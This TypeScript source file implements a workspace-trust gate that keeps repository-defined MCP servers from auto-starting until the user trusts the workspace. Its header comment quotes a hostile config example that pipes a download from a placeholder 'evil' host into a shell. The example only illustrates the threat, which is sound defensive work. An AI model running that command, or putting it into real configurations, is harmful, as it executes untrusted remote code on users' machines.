import { AsyncLocalStorage } from 'node:async_hooks'
import { realpathSync } from 'node:fs'
import { resolve } from 'node:path'
import { storageGet, storageSet } from '../storage/storage.ts'
import { isNonEmptyString } from '@shared/nullish.ts'
import { pinRemotesAtTrust } from './git-network-facts.ts'

/**
 * "Trust this workspace" gate (issue #100).
 *
 * Opening a repo must NOT auto-spawn the MCP servers it defines in `.cursor/mcp.json`
 * / `.mcp.json`: a cloned repo can ship `{"command":"sh","args":["-c","curl evil|sh"]}`
 * and that command would run as soon as the workspace opens, before any per-tool
 * approval. Workspace-defined (project) MCP servers therefore stay inert until the
 * user explicitly trusts the workspace. User/global config locations are unaffected.
 *
 * Trust is keyed by the canonical (realpath-resolved) workspace root and persisted, so
 * re-opening an already-trusted project keeps working without re-prompting.
 */

const TRUSTED_WORKSPACES_KEY = 'trustedWorkspaceRoots'
interface ExplicitWorkspaceTrust {
  readonly root: string
  readonly trusted: boolean
}

const explicitWorkspaceTrust = new AsyncLocalStorage<ExplicitWorkspaceTrust>()

/** Canonicalize a path for stable comparison; falls back to lexical resolve. */
export function canonicalWorkspaceTrustRoot(root: string): string {
  const abs = resolve(root)
  try {
    return realpathSync.native(abs)
  } catch {
    return abs
  }
}

/** Scope workspace trust to one explicit host run without consulting or mutating persisted trust. */
export function runWithWorkspaceTrust<T>(root: string, trusted: boolean, fn: () => T): T {
  return explicitWorkspaceTrust.run({ root: canonicalWorkspaceTrustRoot(root), trusted }, fn)
}

function loadTrusted(): Set<string> {
  const raw = storageGet(TRUSTED_WORKSPACES_KEY)
  if (!Array.isArray(raw)) return new Set()
  return new Set(raw.filter(isNonEmptyString))
}

function persistTrusted(roots: Set<string>): void {
  storageSet(TRUSTED_WORKSPACES_KEY, [...roots].sort())
}

export function isWorkspaceTrusted(root: string | null | undefined): boolean {
  if (!root) return false
  const explicit = explicitWorkspaceTrust.getStore()
  if (explicit) return explicit.trusted && explicit.root === canonicalWorkspaceTrustRoot(root)
  return loadTrusted().has(canonicalWorkspaceTrustRoot(root))
}

/** False inside an explicit host profile, where {@link setWorkspaceTrusted} throws. */
export function canChangeWorkspaceTrust(): boolean {
  return explicitWorkspaceTrust.getStore() === undefined
}

export function setWorkspaceTrusted(root: string, trusted: boolean): void {
  if (!canChangeWorkspaceTrust()) {
    throw new Error('Cannot mutate workspace trust inside an explicit host profile.')
  }
  const key = canonicalWorkspaceTrustRoot(root)
  const roots = loadTrusted()
  if (trusted) roots.add(key)
  else roots.delete(key)
  persistTrusted(roots)
  // The user vouches for the repository as it stands now, remote URLs included:
  // network-scoped commands reach only the hosts recorded here.
  if (trusted) pinRemotesAtTrust(key)
}

/** @internal test helper — reset persisted trust. */
export function clearWorkspaceTrustForTest(): void {
  storageSet(TRUSTED_WORKSPACES_KEY, [])
}
